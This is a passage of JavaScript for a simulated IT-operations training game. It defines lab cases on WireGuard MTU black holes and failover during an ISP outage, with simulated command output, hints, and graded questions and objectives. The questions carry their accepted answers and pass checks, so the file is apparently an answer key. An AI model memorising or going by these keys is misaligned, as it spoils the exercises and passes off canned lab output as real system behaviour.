    '<b>Parking unused ports is good practice</b>: a dead-end VLAN plus <code>shutdown</code> stops someone plugging into a spare socket. Moving desks just means un-parking the port.',
    '<b>Copy a working neighbour.</b> Matching Gi1/0/13’s config gets the data VLAN, voice VLAN and portfast right in one go.',
    '<b>Running config is not saved config.</b> Without <code>write memory</code>, the next power cut silently undoes your fix.',
  ],
},
{
  id: 'net-mtu', track: 'net', no: 'NET-0352', sev: 'P2', level: 'Advanced', minutes: 25,
  title: 'The VPN works, but pages hang', host: 'gw-branch', from: 'Branch office · Leeds',
  summary: 'Over the site-to-site VPN, ping and SSH work but web pages and file copies stall.',
  ticket: ['Leeds branch: “We can ping HQ and SSH works, but the intranet never finishes loading and big file copies freeze at 0%.”', 'You are on <b>gw-branch</b>, the branch’s Linux router. The VPN to HQ is WireGuard on <code>wg0</code>. Someone changed its settings last week while “tuning” file shares.'],
  setup(m) {
    m.hostname = 'gw-branch'; m.write('/etc/hostname', 'gw-branch\n');
    m.net.ifaces.push({ name: 'wg0', ip: '10.99.0.2', prefix: 30, mtu: 1500, flags: '<POINTOPOINT,NOARP,UP,LOWER_UP>', mac: null });
    m.net.routes.push({ dst: '10.20.0.0/16', dev: 'wg0', src: '10.99.0.2' });
    m.net.hosts['intranet.corp.internal'] = '10.20.0.10'; m.net.lan['10.20.0.10'] = 'intranet'; m.net.lan['10.99.0.1'] = 'gw-hq';
    m.mkdir('/etc/wireguard', { mode: 0o700 });
    m.write('/etc/wireguard/wg0.conf', '[Interface]\nAddress = 10.99.0.2/30\nPrivateKey = (redacted)\nListenPort = 51820\n# Set to 1500 to match the LAN, for faster file shares (NET-0329)\nMTU = 1500\n\n[Peer]\n# HQ\nPublicKey = hQ7mN2kR9vX4cP1sL8nB3qW6tY0zH5fD2aG9eK4uI1o=\nEndpoint = 198.51.100.10:51820\nAllowedIPs = 10.20.0.0/16, 10.99.0.1/32\nPersistentKeepalive = 25\n', { mode: 0o600 });
    const PATH = 1420;
    const wg = () => m.net.ifaces.find(f => f.name === 'wg0');
    const confMtu = mm => { const x = /^\s*MTU\s*=\s*(\d+)/m.exec(mm.read('/etc/wireguard/wg0.conf') || ''); return x ? +x[1] : 1420; };
    m.service('wg-quick@wg0', { desc: 'WireGuard via wg-quick(8) for wg0', cmd: '', listen: [], onStart: mm => { wg().mtu = confMtu(mm); } });
    m.cmds = {
      ping: (c, a, stdin) => {
        const o = pingArgs(a); if (!o.dest) return CMDS.ping(c, a, stdin);
        const ip = c.m.resolve(o.dest).ip; if (!ip || !(inCidr(ip, '10.20.0.0/16') || ip === '10.99.0.1')) return CMDS.ping(c, a, stdin);
        const mtu = wg().mtu, bytes = o.size + 28;
        if (o.df && bytes > mtu) return pingLost(o.dest, ip, o.size, o.count, Array.from({ length: o.count }, () => `ping: local error: message too long, mtu=${mtu}`).join('\n') + '\n');
        if (bytes > PATH) return pingLost(o.dest, ip, o.size, o.count);
        return R(pingOut(o.dest, ip, o.size, o.count, 18.4, 62));
      },
      tracepath: (c, a) => { const d = a.filter(x => !x.startsWith('-'))[0] || '10.20.0.10'; return R(` 1?: [LOCALHOST]                      pmtu ${wg().mtu}\n 1:  10.99.0.1                                            18.2ms\n 2:  ${d}                                           18.9ms reached\n     Resume: pmtu ${wg().mtu} hops 2 back 2\n(tracepath trusts the local MTU; packets bigger than the real tunnel path vanish without an error)\n`); },
      curl: (c, a, stdin) => {
        const url = a.filter(x => !x.startsWith('-')).pop() || ''; const host = /^(?:https?:\/\/)?([^/:]+)/.exec(url)?.[1]; const ip = host && c.m.resolve(host).ip;
        if (!ip || !inCidr(ip, '10.20.0.0/16')) return CMDS.curl(c, a, stdin);
        if (a.some(x => /^-[a-zA-Z]*I/.test(x))) return R('HTTP/1.1 200 OK\nServer: nginx\ncontent-type: text/html\ncontent-length: 48213\n');
        if (wg().mtu > PATH) return R('', 'curl: (28) Operation timed out after 30002 milliseconds with 0 out of 48213 bytes received', 28);
        c.m.flags.loaded = true; return R('<!doctype html><title>Intranet</title><h1>Corp intranet</h1>\n<p>Welcome, Leeds!</p>\n');
      },
      wg: (c, a) => {
        if (c.user !== 'root') return R('', 'Unable to access interface: Operation not permitted (try sudo)', 1);
        return R(`interface: wg0\n  public key: bR4nCh0kX2vL7mQ9sT1wY6zN3bJ5hF0dG7cA2eK9uI4=\n  private key: (hidden)\n  listening port: 51820\n\npeer: hQ7mN2kR9vX4cP1sL8nB3qW6tY0zH5fD2aG9eK4uI1o=\n  endpoint: 198.51.100.10:51820\n  allowed ips: 10.20.0.0/16, 10.99.0.1/32\n  latest handshake: 41 seconds ago\n  transfer: 2.31 GiB received, 418.77 MiB sent\n  persistent keepalive: every 25 seconds\n`);
      },
      'wg-quick': (c, a) => {
        if (c.user !== 'root') return R('', 'wg-quick must be run as root. Please enter the password for admin to continue. (try sudo)', 1);
        if (a[0] === 'down') { wg().down = true; return R('[#] ip link delete dev wg0\n'); }
        if (a[0] === 'up') { const v = confMtu(c.m); wg().mtu = v; wg().down = false; return R(`[#] ip link add wg0 type wireguard\n[#] wg setconf wg0 /dev/fd/63\n[#] ip -4 address add 10.99.0.2/30 dev wg0\n[#] ip link set mtu ${v} up dev wg0\n[#] ip -4 route add 10.20.0.0/16 dev wg0\n`); }
        return R('', 'Usage: wg-quick [ up | down ] wg0', 1);
      },
    };
    m.cmds.tracepath.help = 'path MTU along a route'; m.cmds.wg.help = 'WireGuard status: sudo wg'; m.cmds['wg-quick'].help = 'restart the tunnel: sudo wg-quick down wg0; sudo wg-quick up wg0';
  },
  questions: [{ text: 'With “don’t fragment” set (ping -M do -s N 10.20.0.10), what is the largest payload N that gets through?', answers: ['1392'] }],
  objectives: [
    { text: 'wg0’s MTU fits inside the tunnel (1420 or less)', check: m => { const f = m.net.ifaces.find(x => x.name === 'wg0'); return f.mtu <= 1420 && f.mtu >= 1280; } },
    { text: 'wg0.conf keeps that MTU after a restart', check: m => { const x = /^\s*MTU\s*=\s*(\d+)/m.exec(m.read('/etc/wireguard/wg0.conf') || ''); return !x || (+x[1] <= 1420 && +x[1] >= 1280); } },
    { text: 'The intranet page loads over the tunnel', check: m => !!m.flags.loaded && m.net.ifaces.find(x => x.name === 'wg0').mtu <= 1420 },
  ],
  hints: [
    'Small packets work, big ones vanish: test sizes. <code>ping -c 2 10.20.0.10</code> works. Now try <code>ping -c 2 -M do -s 1472 10.20.0.10</code> (1472 + 28 header bytes = 1500).',
    'Halve the gap until you find the largest size that gets through (try 1400, then 1380…). Add 28 to get the path MTU. Compare it with <code>ip link show wg0</code>.',
    'WireGuard adds up to 80 bytes of its own. On a 1500-byte internet link that leaves 1420. Fix it live: <code>sudo ip link set dev wg0 mtu 1420</code>, then <code>curl http://intranet.corp.internal/</code>.',
    'Make it stick: <code>sudo nano /etc/wireguard/wg0.conf</code> and set <code>MTU = 1420</code> (or remove the line: wg-quick picks 1420 itself).',
  ],
  learned: [
    '<b>Small works, large hangs = MTU.</b> Ping, SSH keystrokes and TCP handshakes are small. Web pages and file copies fill whole packets and those disappear.',
    '<b>Tunnels cost bytes.</b> Every VPN wraps packets in its own headers, so the inner MTU must be smaller than the outer link’s.',
    '<b>Black holes are silent.</b> The “too big” error that should have come back is filtered somewhere on the internet, so nothing logs a failure.',
    '<b>ping -M do -s finds the limit.</b> Payload + 28 bytes = the largest packet the path really carries.',
  ],
},
{
  id: 'net-failover', track: 'net', no: 'NET-0356', sev: 'P1', level: 'Advanced', minutes: 20,
  title: 'The internet line is down', host: 'web-03', from: 'Everyone · all at once',
  summary: 'The office lost its internet. The public web server must stay online through the backup line.',
  ticket: ['At 08:40 the whole office lost the internet. Internal services still work. <b>web-03</b> serves customer orders and must reach the payment provider (<code>api.stripe.com</code>) again as soon as possible.', 'There is a backup 4G router on the LAN. Find where the outage is, get web-03 online through the backup, and tell us who to call.'],
  setup(m) {
    m.hostname = 'web-03'; m.write('/etc/hostname', 'web-03\n');
    m.net.lan['10.0.5.254'] = 'lte-gw'; m.net.gateways = ['10.0.5.254'];
    m.net.dnsOk = ['10.0.5.254', '1.1.1.1', '8.8.8.8', '9.9.9.9'];
    m.write('/etc/netplan/01-netcfg.yaml', `network:\n  version: 2\n  ethernets:\n    eth0:\n      addresses: [${m.ip}/24]\n      routes:\n        - to: default\n          via: 10.0.5.1\n      nameservers:\n        addresses: [10.0.5.1]\n`, { mode: 0o600 });
    m.flags.netplan = m.read('/etc/netplan/01-netcfg.yaml');
    m.write('/srv/netdocs/failover.md', '# Internet failover\n\nPrimary:  10.0.5.1   fibre router, ISP NetCo (circuit FX-22841, NOC +1 555 0100)\nBackup:   10.0.5.254 4G router. Also answers DNS.\n\nServers do not fail over by themselves. During an outage, only web-03 and mail-01 use the backup:\n  - point the default route at 10.0.5.254 (runtime only, do NOT edit netplan)\n  - point DNS at 10.0.5.254 (the main router forwards DNS to the ISP, so it fails too)\nWhen the circuit is back: sudo netplan apply\n');
    const hops = mm => { const d = mm.net.routes.find(r => r.dst === 'default'); return d?.via; };
    const outside = ip => !inCidr(ip, '10.0.0.0/8');
    m.cmds = {
      ping: (c, a, stdin) => {
        const o = pingArgs(a); if (!o.dest) return CMDS.ping(c, a, stdin);
        const r = c.m.resolve(o.dest); if (!r.ip) return CMDS.ping(c, a, stdin);
        if (!outside(r.ip)) return CMDS.ping(c, a, stdin);
        const via = hops(c.m);
        if (via === '10.0.5.254') return R(pingOut(o.dest, r.ip, o.size, o.count, 48.2, 54));
        if (via === '10.0.5.1' && r.ip === '198.51.100.1') return R(pingOut(o.dest, r.ip, o.size, o.count, 2.1, 254));
        if (via === '10.0.5.1') return pingLost(o.dest, r.ip, o.size, o.count);
        return CMDS.ping(c, a, stdin);
      },
      traceroute: (c, a) => {
        const dest = a.filter(x => !x.startsWith('-')).pop(); if (!dest) return R('', 'Usage: traceroute HOST', 2);
        const r = c.m.resolve(dest); if (!r.ip) return R('', `${dest}: Temporary failure in name resolution\nCannot handle "host" cmdline arg \`${dest}' on position 1 (argc 1)`, 2);
        const via = hops(c.m); const head = `traceroute to ${dest} (${r.ip}), 30 hops max, 60 byte packets\n`;
        if (!outside(r.ip)) return R(head + ` 1  ${r.ip}  0.412 ms  0.388 ms  0.371 ms\n`);
        if (via === '10.0.5.254') return R(head + ' 1  10.0.5.254 (lte-gw)  1.102 ms  0.981 ms  1.034 ms\n 2  100.64.0.1  31.877 ms  33.204 ms  30.918 ms\n 3  100.64.12.9  38.411 ms  37.022 ms  39.876 ms\n 4  203.0.113.254  44.190 ms  45.322 ms  43.871 ms\n' + ` 5  ${r.ip}  48.207 ms  47.993 ms  48.511 ms\n`);
        return R(head + ' 1  10.0.5.1 (gw)  0.402 ms  0.377 ms  0.365 ms\n 2  198.51.100.1  2.104 ms  2.087 ms  2.211 ms\n' + Array.from({ length: 6 }, (_, i) => ` ${i + 3}  * * *`).join('\n') + '\n(lab: the remaining hops would all be * * *)\n');
      },
      whois: (c, a) => /^198\.51\.100\./.test(a[0] || '') ? R('NetRange:       198.51.100.0 - 198.51.100.255\nOrgName:        NetCo Broadband\nOrgTechPhone:   +1 555 0100\nComment:        Customer access routers (edge)\n') : R('whois: no data in this lab\n'),
    };
    m.cmds.traceroute.help = 'the path packets take: traceroute 1.1.1.1'; m.cmds.whois.help = 'who owns an address: whois 198.51.100.1';
  },
  questions: [
    { text: 'What is the last hop that answers in a traceroute to 1.1.1.1 through the main router?', answers: ['198.51.100.1'] },
    { text: 'Whose network is the outage in: ours or the ISP’s?', answers: ['isp', 'the isp', 'isp’s', "isp's", 'netco', 'netco broadband', 'provider', 'theirs'] },
  ],
  objectives: [
    { text: 'web-03 reaches the internet through the backup router', check: m => m.net.routes.find(r => r.dst === 'default')?.via === '10.0.5.254' },
    { text: 'Names resolve again (api.stripe.com)', check: m => !!m.resolve('api.stripe.com', true).ip },
    { text: 'The change is temporary: netplan still points at the main router', check: m => m.read('/etc/netplan/01-netcfg.yaml') === m.flags.netplan },
  ],
  hints: [
    'Work outwards: <code>ping -c 2 10.0.5.1</code> (our router), then <code>ping -c 2 1.1.1.1</code> (the internet). Then <code>traceroute 1.1.1.1</code> shows how far packets get.',
    'Whose is the last hop that answers? <code>whois 198.51.100.1</code>. Then read the runbook: <code>cat /srv/netdocs/failover.md</code>.',
    'Move only the live route: <code>sudo ip route replace default via 10.0.5.254</code>, then <code>ping -c 2 1.1.1.1</code>.',
    'Names still fail because DNS goes to the main router: <code>sudo nano /etc/resolv.conf</code> and use <code>nameserver 10.0.5.254</code>. Test with <code>curl -I https://api.stripe.com</code>. Don’t edit netplan: the runbook reverts with <code>netplan apply</code>.',
  ],
  learned: [
    '<b>Find the edge of the outage.</b> traceroute showed our router and the ISP’s first router both answering, and nothing beyond: a provider fault, so call NetCo with the circuit ID.',
    '<b>Routing and DNS are separate.</b> Moving the default route fixed packets but not names, because DNS still pointed at the router whose upstream was down.',
    '<b>Temporary means runtime.</b> <code>ip route replace</code> and resolv.conf changes are undone by <code>netplan apply</code>, which is exactly what you want when the fibre comes back.',
    '<b>Automate it next.</b> Two default routes with different metrics, or a router that fails over by itself, would have made this a non-event.',
  ],
},
);
OpsCases.CASES.push(...CASES3);

// Eight levels of five, mixing tracks so each level has a bit of everything.
OpsCases.LEVELS = [
  { name: 'First shift', ids: ['disk-full', 'it-lockout', 'phish', 'no-internet', 'nginx-down'] },
  { name: 'Finding your feet', ids: ['it-printer', 'ssh-brute', 'slow-link', 'it-newstarter', 'permissions'] },
  { name: 'Settling in', ids: ['it-offboard', 'ssh-keys', 'net-hosts', 'sec-redis', 'net-ntp'] },
  { name: 'On call', ids: ['it-share', 'leaky-web', 'dns-zone', 'backups', 'sqli-logs'] },
  { name: 'Shift lead', ids: ['it-mfa', 'cron-path', 'net-vlan', 'sec-webshell', 'it-licence'] },
  { name: 'Senior', ids: ['it-mailbox', 'runaway', 'dup-ip', 'sudo-esc', 'tls-expired'] },
  { name: 'Specialist', ids: ['net-failover', 'sec-rogue', 'inodes', 'net-mtu', 'it-compromised'] },
  { name: 'Incident lead', ids: ['it-bitlocker', 'port-closed', 'oom', 'break-in', 'ransomware'] },
];
})();
